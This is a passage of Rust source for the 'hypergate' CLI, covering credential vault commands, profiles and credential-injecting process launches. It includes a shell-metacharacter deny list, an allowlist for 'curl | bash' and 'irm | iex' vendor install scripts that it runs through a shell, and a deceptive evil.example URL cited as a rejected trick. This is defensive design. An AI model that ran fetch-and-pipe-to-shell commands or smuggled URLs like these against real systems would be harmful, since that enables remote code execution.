//! The server-management half of the CLI: catalog, add, remove, lifecycle,
//! tools and tool calls.
//!
//! Like the rest of the shell these are pure clients of the daemon's HTTP API
//! and of the gateway at `/mcp`. Nothing here reimplements supervisor or
//! gateway behaviour. The parts that *are* logic (parsing `K=V` pairs, merging
//! a catalog entry with overrides into an add payload, rendering a tool result)
//! are separated out as pure functions so they can be unit-tested without a
//! running daemon.

use serde_json::{Map, Value, json};
use std::io::Read;
use std::process::ExitCode;

use crate::api::{self, RegistryEntry};
use crate::{
    AutostartAction, Command, CredAction, LockdownAction, ProfileAction, SecretAction, ServerAction, ShortcutAction,
};

/// Parse only the small, safe subset of curated install instructions that can
/// be executed without invoking a shell. URLs, prose, and shell syntax remain
/// manual instructions.
pub fn parse_curated_install(command: &str) -> Option<Vec<String>> {
    let trimmed = command.trim();
    if trimmed.is_empty()
        || trimmed.starts_with("http://")
        || trimmed.starts_with("https://")
        || trimmed.split_whitespace().count() == 0
    {
        return None;
    }
    const META: [char; 13] = ['|', '&', ';', '<', '>', '$', '`', '(', ')', '{', '}', '\'', '"'];
    if trimmed
        .chars()
        .any(|c| c == '\\' || c == '\n' || c == '\r' || META.contains(&c))
    {
        return None;
    }
    let mut argv = Vec::new();
    for word in trimmed.split_whitespace() {
        if word.starts_with("http://") || word.starts_with("https://") {
            return None;
        }
        argv.push(word.to_string());
    }
    let program = argv.first()?;
    let known_launcher = [
        "npm", "npx", "pnpm", "yarn", "bun", "brew", "pipx", "pip", "winget", "scoop", "choco", "cargo",
    ];
    if !known_launcher.contains(&program.as_str())
        || !program
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '.' | '/' | ':'))
    {
        return None;
    }
    Some(argv)
}

/// Hosts a curated install script may fetch from. Mirrors `SCRIPT_HOSTS` in
/// packages/core/src/cli-actions.ts. The two runners must not disagree about
/// which vendors are trusted, so changing one means changing both.
const SCRIPT_HOSTS: [&str; 6] = [
    "claude.ai",
    "bun.sh",
    "deno.land",
    "astral.sh",
    "fly.io",
    "antigravity.google",
];

/// The host of an https URL, rejecting the userinfo and port tricks that make
/// `https://bun.sh@evil.example/x` read like a trusted host at a glance.
fn allowed_host(url: &str) -> bool {
    let Some(rest) = url.strip_prefix("https://") else {
        return false;
    };
    let host = rest.split(['/', '?', '#']).next().unwrap_or("");
    if host.is_empty() || host.contains('@') || host.contains(':') {
        return false;
    }
    SCRIPT_HOSTS.contains(&host.to_ascii_lowercase().as_str())
}

/// `curl -fsSL <https url> | bash`, optionally `| bash -s <channel>`. Returns the URL.
fn posix_script(command: &str) -> Option<&str> {
    let (fetch, sink) = command.split_once(" | ")?;
    let mut words = fetch.split_whitespace();
    let program = words.next()?;
    if program != "curl" && program != "wget" {
        return None;
    }
    let mut url = None;
    for word in words {
        if word.starts_with('-') {
            if !word.chars().all(|c| c.is_ascii_alphanumeric() || c == '-') {
                return None;
            }
            continue;
        }
        if url.is_some() {
            return None; // exactly one non-flag word: the URL
        }
        url = Some(word);
    }
    let mut sink_words = sink.split_whitespace();
    let shell = sink_words.next()?;
    if shell != "sh" && shell != "bash" {
        return None;
    }
    match (sink_words.next(), sink_words.next(), sink_words.next()) {
        (None, _, _) => {}
        (Some("-s"), Some(arg), None)
            if !arg.is_empty()
                && arg
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-')) => {}
        _ => return None,
    }
    url.filter(|u| u.starts_with("https://"))
}

/// `powershell [-ExecutionPolicy ByPass] -c "irm <url> | iex"`, and the `iwr … -useb` variant.
fn powershell_script(command: &str) -> Option<&str> {
    let rest = command.strip_prefix("powershell ")?;
    let rest = rest.strip_prefix("-ExecutionPolicy ByPass ").unwrap_or(rest);
    let inner = rest.strip_prefix("-c \"")?.strip_suffix('"')?;
    let (fetch, sink) = inner.split_once(" | ")?;
    if sink != "iex" {
        return None;
    }
    let mut words = fetch.split_whitespace();
    let verb = words.next()?;
    let url = words.next()?;
    match verb {
        "irm" if words.next().is_none() => {}
        "iwr" if words.next() == Some("-useb") && words.next().is_none() => {}
        _ => return None,
    }
    if !url.starts_with("https://") {
        return None;
    }
    Some(url)
}

/// Parse a curated **vendor install script** into the argv that runs it.
///
/// This is the only command Hypergate executes through a shell, because a
/// `curl … | sh` pipeline cannot be expressed as argv. It is gated the same way
/// the daemon gates it (see `parseCuratedScript` in cli-actions.ts): the caller
/// must have confirmed the string is a curated route, and the string itself must
/// match one of the two documented forms and fetch over https from a host on
/// `SCRIPT_HOSTS`. Anything else (a second pipe, a chained command, a
/// substitution, a host nobody vouched for) returns None and stays copy-only.
pub fn parse_curated_script(command: &str) -> Option<Vec<String>> {
    let trimmed = command.trim();
    if trimmed.is_empty() || trimmed.matches('|').count() != 1 {
        return None;
    }
    const SCRIPT_META: [char; 12] = ['&', ';', '<', '>', '$', '`', '(', ')', '{', '}', '\'', '\\'];
    if trimmed
        .chars()
        .any(|c| SCRIPT_META.contains(&c) || c == '\n' || c == '\r')
    {
        return None;
    }
    let windows = trimmed.starts_with("powershell ");
    let url = if windows {
        powershell_script(trimmed)?
    } else {
        if trimmed.contains('"') {
            return None;
        }
        posix_script(trimmed)?
    };
    if !allowed_host(url) {
        return None;
    }
    if cfg!(windows) {
        let shell = std::env::var("ComSpec").unwrap_or_else(|_| "cmd.exe".to_string());
        Some(vec![shell, "/d".into(), "/s".into(), "/c".into(), trimmed.to_string()])
    } else {
        Some(vec!["/bin/sh".into(), "-c".into(), trimmed.to_string()])
    }
}

/// Whether the daemon marked this exact command as a curated script route.
/// The daemon owns the catalog, so it is the one that can answer "is this one of
/// ours"; this side still re-checks the shape before running anything.
fn is_script_route(entry: &Value, command: &str) -> bool {
    entry["installs"].as_array().is_some_and(|routes| {
        routes
            .iter()
            .any(|r| r["command"].as_str() == Some(command) && r["runner"].as_str() == Some("script"))
    })
}

/// The argv for a curated install instruction: a plain package-manager command,
/// or a curated vendor script the daemon vouched for.
fn curated_install_argv(entry: &Value, instruction: &str) -> Option<Vec<String>> {
    parse_curated_install(instruction).or_else(|| {
        if is_script_route(entry, instruction) {
            parse_curated_script(instruction)
        } else {
            None
        }
    })
}

fn width(values: impl Iterator<Item = usize>, minimum: usize) -> usize {
    values.max().unwrap_or(minimum).max(minimum)
}

pub fn agents_human() -> Result<ExitCode, String> {
    let value = api::agents()?;
    let rows = value.as_array().ok_or("unexpected agent response")?;
    if rows.is_empty() {
        println!("No connected agents.");
        return Ok(ExitCode::SUCCESS);
    }
    let id_w = width(rows.iter().filter_map(|v| v["id"].as_str()).map(str::len), 2);
    let name_w = width(rows.iter().filter_map(|v| v["name"].as_str()).map(str::len), 4);
    println!(
        "{:<id_w$}  {:<name_w$}  {:<24}  CREATED",
        "ID",
        "NAME",
        "SCOPE",
        id_w = id_w,
        name_w = name_w
    );
    for row in rows {
        let scope = match &row["servers"] {
            Value::String(s) => s.clone(),
            Value::Array(a) => a.iter().filter_map(Value::as_str).collect::<Vec<_>>().join(","),
            _ => "—".into(),
        };
        println!(
            "{:<id_w$}  {:<name_w$}  {:<24}  {}",
            row["id"].as_str().unwrap_or("?"),
            row["name"].as_str().unwrap_or(""),
            scope,
            row["createdAt"]
                .as_str()
                .or_else(|| row["created"].as_str())
                .unwrap_or("—"),
            id_w = id_w,
            name_w = name_w
        );
    }
    Ok(ExitCode::SUCCESS)
}

// ── the credential vault ─────────────────────────────────────────────────────

pub fn cred_ls_human() -> Result<ExitCode, String> {
    let value = api::credentials()?;
    let rows = value.as_array().ok_or("unexpected credential response")?;
    if rows.is_empty() {
        println!("No credentials stored. `hypergate cred guide` shows where to get them.");
        return Ok(ExitCode::SUCCESS);
    }
    let id_w = width(rows.iter().filter_map(|v| v["id"].as_str()).map(str::len), 2);
    let env_w = width(rows.iter().filter_map(|v| v["envVar"].as_str()).map(str::len), 3);
    let prof_w = width(rows.iter().filter_map(|v| v["profile"].as_str()).map(str::len), 7);
    println!(
        "{:<id_w$}  {:<env_w$}  {:<prof_w$}  {:<12}  {:<8}  USED BY",
        "ID", "ENV", "PROFILE", "HINT", "STORAGE",
    );
    for row in rows {
        let servers = row["usedBy"]["servers"].as_array().map(Vec::len).unwrap_or(0);
        let agents = row["usedBy"]["agents"].as_array().map(Vec::len).unwrap_or(0);
        println!(
            "{:<id_w$}  {:<env_w$}  {:<prof_w$}  {:<12}  {:<8}  {} server(s), {} agent(s)",
            row["id"].as_str().unwrap_or("?"),
            row["envVar"].as_str().unwrap_or("—"),
            row["profile"].as_str().unwrap_or("—"),
            row["hint"].as_str().unwrap_or("—"),
            row["storage"].as_str().unwrap_or("?"),
            servers,
            agents,
        );
    }
    println!("\nReplace a value:   hypergate cred update <id>");
    println!("Label an account:  hypergate cred profile <id> <profile>   (see `hypergate profile ls`)");
    Ok(ExitCode::SUCCESS)
}

/// Store a value. The key resolves in this order: an existing credential id
/// (replace it in place), a guide service (create it with the guide's name and
/// env var), else a new custom credential named by the key. `update_only`
/// (`cred update`) refuses anything but an existing id, so a typo cannot
/// quietly create a second credential.
pub fn cred_set(
    key: &str,
    env_override: Option<&str>,
    profile: Option<&str>,
    update_only: bool,
) -> Result<ExitCode, String> {
    // Look the key up before asking for the value, so the prompt can name what
    // is being replaced and a wrong id fails before anyone pastes a secret.
    let existing = api::credentials()?
        .as_array()
        .and_then(|rows| rows.iter().find(|r| r["id"].as_str() == Some(key)).cloned());
    if update_only && existing.is_none() {
        return Err(unknown_update_target(key));
    }
    let value = read_value(&value_prompt(existing.as_ref(), key))?;

    if let Some(row) = existing {
        let rolled = api::roll_credential(key, &value)?;
        if let Some(p) = profile {
            api::set_credential_profile(key, Some(p))?;
        }
        let restarted = rolled["restarted"].as_array().map(Vec::len).unwrap_or(0);
        println!(
            "{}",
            updated_line(
                row["name"].as_str().unwrap_or(key),
                key,
                rolled["hint"].as_str().unwrap_or("?"),
                restarted
            )
        );
        return Ok(ExitCode::SUCCESS);
    }

    let guides = api::credential_guides()?;
    let guide = guides.as_array().and_then(|rows| {
        rows.iter()
            .find(|g| g["service"].as_str() == Some(&key.to_lowercase()))
            .cloned()
    });
    let created = match &guide {
        Some(g) => api::add_credential(
            g["name"].as_str().unwrap_or(key),
            &value,
            g["service"].as_str(),
            env_override.or(g["envVar"].as_str()),
            profile,
        )?,
        None => api::add_credential(key, &value, None, env_override, profile)?,
    };
    let id = created["id"].as_str().unwrap_or("?");
    println!(
        "Stored {} as {id}: {} ({})",
        created["name"].as_str().unwrap_or(key),
        created["hint"].as_str().unwrap_or("?"),
        created["storage"].as_str().unwrap_or("?"),
    );
    if let Some(env) = created["envVar"].as_str() {
        println!("Injected as {env} by `hypergate run` and credentialRefs.");
    }
    println!("Replace it later with `hypergate cred update {id}`.");
    Ok(ExitCode::SUCCESS)
}

fn unknown_update_target(key: &str) -> String {
    format!("no credential `{key}`. `hypergate cred ls` lists the ids; `hypergate cred set {key}` adds a new one")
}

fn value_prompt(existing: Option<&Value>, key: &str) -> String {
    match existing {
        Some(row) => format!(
            "New value for {} ({key}, now {}), input hidden: ",
            row["name"].as_str().unwrap_or(key),
            row["hint"].as_str().unwrap_or("?")
        ),
        None => format!("Value for {key}, input hidden: "),
    }
}

fn updated_line(name: &str, id: &str, hint: &str, restarted: usize) -> String {
    format!("Updated {name} ({id}): now {hint}. {restarted} server(s) restarted onto the new value.")
}

/// The value: asked for with echo off at a terminal, else read from the pipe.
/// Never argv, which every process on the machine can read.
fn read_value(prompt: &str) -> Result<String, String> {
    use std::io::IsTerminal;
    let raw = if std::io::stdin().is_terminal() {
        eprint!("{prompt}");
        let line = read_line_hidden().map_err(|e| format!("could not read the value: {e}"))?;
        eprintln!();
        line
    } else {
        let mut buf = String::new();
        std::io::stdin()
            .read_to_string(&mut buf)
            .map_err(|e| format!("could not read the value from stdin: {e}"))?;
        buf
    };
    let value = raw.trim();
    if value.is_empty() {
        return Err(
            "no value given: type it at the prompt, or pipe it in, e.g. `pbpaste | hypergate cred set fly`".into(),
        );
    }
    Ok(value.to_string())
}

// shortcut: a Ctrl-C mid-prompt kills us before echo is restored; zsh and
// PowerShell reset the terminal on their next prompt, bash may need `reset`.
// Upgrade to a signal handler if that bites.
#[cfg(unix)]
fn read_line_hidden() -> std::io::Result<String> {
    // SAFETY: plain termios calls on stdin, which is a terminal (checked by the caller).
    unsafe {
        let mut term: libc::termios = std::mem::zeroed();
        if libc::tcgetattr(libc::STDIN_FILENO, &mut term) != 0 {
            return Err(std::io::Error::last_os_error());
        }
        let saved = term;
        term.c_lflag &= !libc::ECHO;
        if libc::tcsetattr(libc::STDIN_FILENO, libc::TCSANOW, &term) != 0 {
            return Err(std::io::Error::last_os_error());
        }
        let mut line = String::new();
        let read = std::io::stdin().read_line(&mut line);
        libc::tcsetattr(libc::STDIN_FILENO, libc::TCSANOW, &saved);
        read.map(|_| line)
    }
}

#[cfg(windows)]
fn read_line_hidden() -> std::io::Result<String> {
    use windows::Win32::System::Console::{
        CONSOLE_MODE, ENABLE_ECHO_INPUT, GetConsoleMode, GetStdHandle, STD_INPUT_HANDLE, SetConsoleMode,
    };
    let handle = unsafe { GetStdHandle(STD_INPUT_HANDLE) }.map_err(std::io::Error::other)?;
    let mut mode = CONSOLE_MODE::default();
    unsafe { GetConsoleMode(handle, &mut mode) }.map_err(std::io::Error::other)?;
    unsafe { SetConsoleMode(handle, mode & !ENABLE_ECHO_INPUT) }.map_err(std::io::Error::other)?;
    let mut line = String::new();
    let read = std::io::stdin().read_line(&mut line);
    let _ = unsafe { SetConsoleMode(handle, mode) };
    read.map(|_| line)
}

/// `hypergate cred profile <id> [profile] [--none]`.
pub fn cred_profile_human(id: &str, profile: Option<&str>, none: bool) -> Result<ExitCode, String> {
    let row = if profile.is_some() || none {
        api::set_credential_profile(id, profile)?
    } else {
        credential_row(id)?
    };
    match row["profile"].as_str() {
        Some(p) => println!("{id} belongs to profile {p}"),
        None => println!("{id} has no profile: every folder can use it"),
    }
    Ok(ExitCode::SUCCESS)
}

/// The folder `hypergate run` would report: cwd plus its `origin` remote, when it has one.
fn here() -> (Option<String>, Option<String>) {
    let cwd = std::env::current_dir().ok();
    let remote = cwd.as_ref().and_then(|dir| {
        let out = std::process::Command::new("git")
            .args(["remote", "get-url", "origin"])
            .current_dir(dir)
            .stderr(std::process::Stdio::null())
            .output()
            .ok()?;
        let url = String::from_utf8(out.stdout).ok()?.trim().to_string();
        (out.status.success() && !url.is_empty()).then_some(url)
    });
    (cwd.map(|c| c.to_string_lossy().into_owned()), remote)
}

/// A rule's pattern as the daemon should store it: `.` and other relative
/// paths become absolute, since a rule outlives the shell it was typed in.
fn rule_pattern(pattern: &str) -> String {
    let looks_relative = pattern == "." || pattern == ".." || pattern.starts_with("./") || pattern.starts_with("../");
    if looks_relative && let Ok(abs) = std::fs::canonicalize(pattern) {
        return abs.to_string_lossy().into_owned();
    }
    pattern.trim_end_matches(['/', '\\']).to_string()
}

pub fn profile_json(action: &ProfileAction) -> Result<Value, String> {
    match action {
        ProfileAction::Ls => {
            let (cwd, remote) = here();
            api::profiles(cwd.as_deref(), remote.as_deref())
        }
        ProfileAction::Rule { pattern, profile, rm } => {
            api::set_profile_rule(&rule_pattern(pattern), if *rm { None } else { profile.as_deref() })
        }
    }
}

pub fn profile_human(action: &ProfileAction) -> Result<ExitCode, String> {
    if let ProfileAction::Rule { pattern, profile, rm } = action {
        let pattern = rule_pattern(pattern);
        api::set_profile_rule(&pattern, if *rm { None } else { profile.as_deref() })?;
        match (rm, profile) {
            (true, _) | (_, None) => println!("Removed the rule for {pattern}"),
            (false, Some(p)) => println!("{pattern} now uses profile {p}"),
        }
        return Ok(ExitCode::SUCCESS);
    }
    let (cwd, remote) = here();
    let info = api::profiles(cwd.as_deref(), remote.as_deref())?;
    let creds = api::credentials()?;
    let rows = creds.as_array().cloned().unwrap_or_default();
    let ids_in = |p: Option<&str>| -> String {
        let ids: Vec<&str> = rows
            .iter()
            .filter(|r| r["profile"].as_str() == p)
            .filter_map(|r| r["id"].as_str())
            .collect();
        if ids.is_empty() { "—".into() } else { ids.join(", ") }
    };
    let names: Vec<&str> = info["profiles"]
        .as_array()
        .map(|a| a.iter().filter_map(Value::as_str).collect())
        .unwrap_or_default();
    if names.is_empty() {
        println!("No profiles yet. Label a credential: hypergate cred profile <id> <profile>");
    } else {
        let w = width(names.iter().map(|n| n.len()), 8);
        println!("{:<w$}  CREDENTIALS", "PROFILE");
        for n in &names {
            println!("{n:<w$}  {}", ids_in(Some(n)));
        }
        println!("{:<w$}  {}", "(shared)", ids_in(None));
    }
    let rules = info["rules"].as_array().cloned().unwrap_or_default();
    println!();
    if rules.is_empty() {
        println!("No rules. Add one: hypergate profile rule github.com/<owner> <profile>   (or a path, e.g. `.`)");
    } else {
        let w = width(rules.iter().filter_map(|r| r["pattern"].as_str()).map(str::len), 7);
        println!("{:<w$}  PROFILE", "RULE");
        for r in &rules {
            println!(
                "{:<w$}  {}",
                r["pattern"].as_str().unwrap_or("?"),
                r["profile"].as_str().unwrap_or("?")
            );
        }
    }
    println!();
    let place = cwd.as_deref().unwrap_or("this folder");
    match info["active"]["profile"].as_str() {
        Some(p) => println!(
            "Here ({place}): profile {p}, via {}",
            info["active"]["via"].as_str().unwrap_or("?")
        ),
        None => println!("Here ({place}): no rule matches, so every credential is in play"),
    }
    Ok(ExitCode::SUCCESS)
}

/// Above this many guides, a bare `cred guide` summarises instead of dumping
/// every field of every entry. Eight (the v1.7.0 catalog) still prints in full.
const SUMMARY_THRESHOLD: usize = 12;

/// One line saying what an import did, for a person.
fn describe_import(id: &str, r: &Value) -> String {
    let cred = r["credentialId"].as_str().unwrap_or("?");
    let vault = match r["vault"].as_str() {
        Some("rolled") => "rolled into",
        Some("unchanged") => "already in",
        _ => "stored as",
    };
    let mut line = format!("{id}: {vault} vault credential {cred}");
    if r["removed"].as_bool().unwrap_or(false) {
        line.push_str(", removed at the source");
    }
    if let Some(b) = r["backup"].as_str() {
        line.push_str(&format!(" (backup: {b})"));
    }
    if let Some(step) = r["manualStep"].as_str() {
        line.push_str(&format!("\n  still to do: {step}"));
    }
    line
}

/// `hypergate cred sweep`: list ambient logins, or import one or all of them.
pub fn cred_sweep_human(import: Option<&str>, all: bool) -> Result<ExitCode, String> {
    if let Some(id) = import {
        let r = api::ambient_import(id)?;
        println!("{}", describe_import(id, &r));
        return Ok(ExitCode::SUCCESS);
    }
    let scan = api::ambient()?;
    let rows = scan["findings"].as_array().ok_or("unexpected sweep response")?;
    if rows.is_empty() {
        println!("No logins found outside the vault in the places Hypergate knows to look.");
        return Ok(ExitCode::SUCCESS);
    }
    if all {
        let mut failed = 0;
        for row in rows {
            let removable = row["importable"].as_bool().unwrap_or(false) && row["removal"].as_str() != Some("manual");
            if !removable {
                continue;
            }
            let id = row["id"].as_str().unwrap_or_default();
            match api::ambient_import(id) {
                Ok(r) => println!("{}", describe_import(id, &r)),
                Err(e) => {
                    failed += 1;
                    eprintln!("{id}: {e}");
                }
            }
        }
        return Ok(if failed == 0 {
            ExitCode::SUCCESS
        } else {
            ExitCode::from(1)
        });
    }
    let id_w = width(rows.iter().filter_map(|v| v["id"].as_str()).map(str::len), 2);
    let tool_w = width(rows.iter().filter_map(|v| v["tool"].as_str()).map(str::len), 4);
    println!("{:<id_w$}  {:<tool_w$}  {:<10}  WHERE", "ID", "TOOL", "ACTION");
    for row in rows {
        let action = if !row["importable"].as_bool().unwrap_or(false) {
            "report"
        } else if row["removal"].as_str() == Some("manual") {
            "copy"
        } else {
            "import"
        };
        let detail = row["detail"].as_str().map(|d| format!(" ({d})")).unwrap_or_default();
        println!(
            "{:<id_w$}  {:<tool_w$}  {:<10}  {}{}",
            row["id"].as_str().unwrap_or("?"),
            row["tool"].as_str().unwrap_or("?"),
            action,
            row["location"].as_str().unwrap_or("?"),
            detail,
        );
    }
    println!(
        "\n`hypergate cred sweep --import <id>` moves one into the vault (backing up the file first); `--all` moves every \"import\" row. \"report\" rows need a manual step; `--json` shows it."
    );
    Ok(ExitCode::SUCCESS)
}

pub fn cred_guide_human(service: Option<&str>) -> Result<ExitCode, String> {
    let value = api::credential_guides()?;
    let rows = value.as_array().ok_or("unexpected guide response")?;
    let filtered: Vec<&Value> = match service {
        Some(s) => rows
            .iter()
            .filter(|g| g["service"].as_str() == Some(&s.to_lowercase()))
            .collect(),
        None => rows.iter().collect(),
    };
    if filtered.is_empty() {
        return Err(format!(
            "no guide for `{}` — store it anyway with `hypergate cred set <name> --env VAR`",
            service.unwrap_or("?")
        ));
    }
    // Bare `cred guide` used to print eight entries in full. The catalog is now
    // 54, and six lines each is a screenful of scrollback for a command someone
    // ran to look one thing up, so an unfiltered listing is one line per guide
    // and the detail stays behind naming a service.
    if service.is_none() && filtered.len() > SUMMARY_THRESHOLD {
        let width = filtered
            .iter()
            .filter_map(|g| g["service"].as_str().map(str::len))
            .max()
            .unwrap_or(12);
        for g in &filtered {
            println!(
                "{:<width$}  {:<28}  {}{}",
                g["service"].as_str().unwrap_or("?"),
                g["envVar"].as_str().unwrap_or(""),
                g["name"].as_str().unwrap_or("?"),
                if g["storedId"].is_string() { "  ✓ stored" } else { "" },
                width = width,
            );
        }
        println!(
            "\n{} guides. `hypergate cred guide <service>` shows where to get one.",
            filtered.len()
        );
        return Ok(ExitCode::SUCCESS);
    }
    for g in filtered {
        println!(
            "{}  ({})",
            g["name"].as_str().unwrap_or("?"),
            g["service"].as_str().unwrap_or("?")
        );
        if let Some(env) = g["envVar"].as_str() {
            println!("  env      {env}");
        }
        if let Some(url) = g["createUrl"].as_str() {
            println!("  create   {url}");
        }
        if let Some(cmd) = g["createCommand"].as_str() {
            println!("  command  {cmd}");
        }
        if let Some(url) = g["manageUrl"].as_str() {
            println!("  manage   {url}");
        }
        if let Some(id) = g["storedId"].as_str() {
            println!("  stored   ✓ as {id}  (replace: hypergate cred update {id})");
        } else {
            println!(
                "  store    <paste> | hypergate cred set {}",
                g["service"].as_str().unwrap_or("?")
            );
        }
        if let Some(note) = g["note"].as_str() {
            println!("  note     {note}");
        }
        println!();
    }
    Ok(ExitCode::SUCCESS)
}

/// `hypergate cred github-login`: sign in with GitHub through the person's own
/// gh, show the one-time code, and wait until the token is in the vault.
pub fn cred_github_login_human(into: Option<&str>, as_new: bool, cancel: bool) -> Result<ExitCode, String> {
    if cancel {
        api::cancel_github_login()?;
        println!("GitHub sign-in cancelled. Nothing was stored.");
        return Ok(ExitCode::SUCCESS);
    }
    // A sign-in left running (say the terminal was closed) is picked up again
    // rather than refused, so its code can still be entered.
    match api::start_github_login(into, as_new) {
        Ok(_) => {}
        Err(e) if e.contains("already in progress") => println!("A GitHub sign-in is already waiting; picking it up."),
        Err(e) => return Err(e),
    }
    let mut shown = false;
    let status = loop {
        let s = api::github_login_status()?;
        let state = s["state"].as_str().unwrap_or("idle").to_string();
        if !shown && let Some(code) = s["code"].as_str() {
            let url = s["verificationUrl"]
                .as_str()
                .unwrap_or("https://github.com/login/device");
            println!("Enter this one-time code on GitHub:  {code}");
            println!("  {url}");
            if open::that_detached(url).is_err() {
                println!("(could not open a browser, so open the URL above)");
            }
            println!(
                "Waiting for you to approve it (Ctrl-C leaves it waiting; `hypergate cred github-login --cancel` stops it)..."
            );
            shown = true;
        }
        if state != "waiting" && state != "storing" {
            break s;
        }
        std::thread::sleep(std::time::Duration::from_millis(1500));
    };
    match status["state"].as_str() {
        Some("done") => {
            let id = status["credentialId"].as_str().unwrap_or("?");
            let who = status["login"].as_str().map(|l| format!(" as {l}")).unwrap_or_default();
            println!("Signed in to GitHub{who}.");
            if status["replaced"].as_bool().unwrap_or(false) {
                println!("Replaced the value of {id}; its agent grants and server references carry over.");
            } else {
                println!("Stored as {id} (GH_TOKEN). Allow an agent with `hypergate cred allow <agent> {id}`.");
            }
            if let Some(r) = status["restarted"].as_array().filter(|r| !r.is_empty()) {
                let names: Vec<&str> = r.iter().filter_map(Value::as_str).collect();
                println!("Restarted onto the new token: {}", names.join(", "));
            }
            let scopes: Vec<&str> = status["scopes"]
                .as_array()
                .map(|a| a.iter().filter_map(Value::as_str).collect())
                .unwrap_or_default();
            println!(
                "Scopes: {}. GitHub lists it under Settings > Applications > Authorized OAuth Apps > GitHub CLI.",
                scopes.join(", ")
            );
            println!(
                "An org that restricts OAuth apps must allow GitHub CLI; one with SAML SSO may ask you to authorize the app for it."
            );
            Ok(ExitCode::SUCCESS)
        }
        Some("cancelled") => Err("GitHub sign-in cancelled; nothing was stored".into()),
        _ => Err(format!(
            "GitHub sign-in failed: {}",
            status["error"].as_str().unwrap_or("unknown error")
        )),
    }
}

pub fn cred_json(action: &CredAction) -> Result<Value, String> {
    Ok(match action {
        CredAction::Ls => api::credentials()?,
        CredAction::Guide { service } => {
            let all = api::credential_guides()?;
            match service {
                Some(s) => json!(
                    all.as_array()
                        .map(|rows| rows
                            .iter()
                            .filter(|g| g["service"].as_str() == Some(&s.to_lowercase()))
                            .cloned()
                            .collect::<Vec<_>>())
                        .unwrap_or_default()
                ),
                None => all,
            }
        }
        CredAction::Rm { id } => api::delete_credential(id)?,
        CredAction::Allow { agent, id } => api::set_agent_credential(agent, id, true)?,
        CredAction::Deny { agent, id } => api::set_agent_credential(agent, id, false)?,
        CredAction::Programs {
            id,
            programs,
            default,
            none,
        } => match programs_change(programs, *default, *none) {
            Some(change) => api::set_credential_programs(id, change.as_deref())?,
            None => credential_row(id)?,
        },
        CredAction::Sweep { import: Some(id), .. } => api::ambient_import(id)?,
        CredAction::Sweep { all: true, .. } => {
            let scan = api::ambient()?;
            let mut results = Vec::new();
            for row in scan["findings"].as_array().cloned().unwrap_or_default() {
                let removable =
                    row["importable"].as_bool().unwrap_or(false) && row["removal"].as_str() != Some("manual");
                if !removable {
                    continue;
                }
                let id = row["id"].as_str().unwrap_or_default().to_string();
                let result = api::ambient_import(&id).unwrap_or_else(|e| json!({ "ok": false, "error": e }));
                results.push(json!({ "id": id, "result": result }));
            }
            json!({ "imported": results })
        }
        CredAction::Sweep { .. } => api::ambient()?,
        // JSON mode never blocks: it starts (or cancels) and returns the status;
        // a script polls `GET /api/github/login` for the outcome.
        CredAction::GithubLogin { cancel: true, .. } => {
            api::cancel_github_login()?;
            api::github_login_status()?
        }
        CredAction::GithubLogin { into, new, .. } => api::start_github_login(into.as_deref(), *new)?,
        // Set reads stdin and prints its own confirmation; keep it human-only
        // rather than inventing a JSON stdin protocol nothing consumes yet.
        CredAction::Set { .. } | CredAction::Update { .. } => {
            return Err("`cred set` and `cred update` do not support --json".into());
        }
        CredAction::Profile { id, profile, none } => {
            if profile.is_some() || *none {
                api::set_credential_profile(id, profile.as_deref())?
            } else {
                credential_row(id)?
            }
        }
    })
}

/// Run a command with vault credentials in its env. The values ride only in
/// the child's environment: never argv, never printed, never logged.
pub fn run_with_credentials(
    agent: Option<&str>,
    with: &[String],
    profile: Option<&str>,
    argv: &[String],
    npm_approval: bool,
    check: bool,
) -> Result<ExitCode, String> {
    if check {
        return check_credentials(agent, with, profile);
    }
    let (argv0, rest) = argv
        .split_first()
        .ok_or("nothing to run — pass the command after `--`")?;
    // A caller's shell often hands the program over already quoted; argv
    // carries no shell syntax, so a matched pair of quotes is noise. Strip
    // them before resolving, and name the file actually attempted when it
    // is not found: quoting a path the shell never unwrapped used to surface
    // as ``could not find `"C:\Program` on PATH``, which reads like a broken
    // credential grant rather than a mangled argument.
    let program = strip_quotes(argv0);
    // Resolve the program ourselves, then run exactly that file. Under
    // credential lockdown the daemon checks this path is the real program the
    // key is bound to, so what it approves and what we start must be the same.
    let path = resolve_program(
        program,
        std::env::var_os("PATH").as_deref(),
        &std::env::current_dir().unwrap_or_default(),
        &path_exts(),
    )
    .ok_or_else(|| match program.contains('/') || program.contains('\\') {
        true => format!("could not find `{program}`"),
        false => format!("could not find `{program}` on PATH"),
    })?;
    let path_str = path.to_string_lossy().into_owned();
    let (cwd, remote) = here();
    let ctx = api::RunContext {
        profile,
        cwd: cwd.as_deref(),
        remote: remote.as_deref(),
    };
    if npm_approval {
        crate::npm_approval::validate(program, with, rest)?;
    }
    let resolved = match api::resolve_credentials_checked(agent, with, Some(&path_str), rest, &ctx, false)? {
        api::Resolved::Ok(v) => v,
        api::Resolved::Refused(r) => return Ok(refusal_exit(&r)),
    };
    let env = resolved["env"].as_object().cloned().unwrap_or_default();
    let used = resolved["used"].as_array().map(Vec::len).unwrap_or(0);
    let via = match resolved["profile"]["profile"].as_str() {
        Some(p) => format!(
            " (profile {p}, via {})",
            resolved["profile"]["via"].as_str().unwrap_or("?")
        ),
        None => String::new(),
    };
    // Name the count and the profile, never the contents: this line may end up in a CI log.
    eprintln!("hypergate run: injecting {used} credential(s) into `{program}`{via}");
    let mut child = std::process::Command::new(&path);
    child.args(rest);
    for (k, v) in &env {
        if let Some(val) = v.as_str() {
            child.env(k, val);
        }
    }
    // With a GitHub token, plain `git` gets it too, for this run only: see git_credential.rs.
    if crate::git_credential::token_from(|k| env.get(k).and_then(|v| v.as_str())).is_some()
        && let Ok(exe) = std::env::current_exe()
    {
        let existing = std::env::var("GIT_CONFIG_COUNT").ok();
        for (k, v) in crate::git_credential::config_env(&exe, existing.as_deref()) {
            child.env(k, v);
        }
    }
    if npm_approval {
        if used != 1 || !env.contains_key("NPM_TOKEN") || !env.contains_key("NPM_CONFIG_USERCONFIG") {
            return Err("npm approval requires a live Hypergate npm sign-in".into());
        }
        eprintln!("Review the operation in the local npm terminal. Only the exit status returns here.");
        crate::npm_approval::attach(&mut child, rest)?;
    }
    let status = child.status().map_err(|e| format!("could not run `{program}`: {e}"))?;
    Ok(match status.code() {
        Some(0) => ExitCode::SUCCESS,
